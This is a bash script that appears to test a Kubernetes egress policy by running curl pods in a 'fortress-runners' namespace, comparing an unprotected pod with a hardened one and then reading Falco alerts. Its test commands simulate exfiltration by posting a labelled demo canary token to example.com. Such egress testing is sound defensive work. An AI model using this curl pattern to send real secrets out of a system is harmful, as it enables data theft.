#!/usr/bin/env bash
set -euo pipefail

NS="fortress-runners"
CANARY="fortress-canary-demo-only-not-real"

run_sim_pod() {
  local pod_name="$1"
  local role_label="$2"
  local cmd_str="$3"

  kubectl run "$pod_name" -n "$NS" \
    --image=curlimages/curl:8.11.1 \
    --restart=Never \
    --labels="role=$role_label" \
    --env="CANARY_TOKEN=$CANARY" \
    -- sh -c "$cmd_str"

  if ! kubectl wait --for=condition=Ready "pod/$pod_name" -n "$NS" --timeout=90s >/dev/null 2>&1; then
    kubectl get pod "$pod_name" -n "$NS" -o wide
    kubectl describe pod "$pod_name" -n "$NS" | tail -n 25
  fi

  # Wait briefly for one-shot sh command to complete
  sleep 6
  kubectl logs -n "$NS" "$pod_name" || true
  kubectl delete pod -n "$NS" "$pod_name" --ignore-not-found
}

echo "[1/3] Testing unprotected runner pod (no egress block)..."
run_sim_pod "sim-unprotected" "unprotected-runner" \
  'curl -sS -m 5 --data-urlencode "leak=$CANARY" https://example.com >/dev/null && echo "UNPROTECTED_EGRESS_SUCCEEDED" || echo "UNPROTECTED_EGRESS_FAILED"'

echo "[2/3] Testing hardened build-runner pod (default-deny egress active)..."
run_sim_pod "sim-hardened" "build-runner" \
  'if curl -sS -m 5 --data-urlencode "leak=$CANARY" https://example.com >/dev/null 2>&1; then echo "ERROR_EGRESS_ALLOWED"; else echo "BLOCKED_BY_NETWORK_POLICY"; fi'

echo "[3/3] Checking recent Falco runtime alerts..."
kubectl logs -n falco -l app.kubernetes.io/name=falco --tail=20 || true
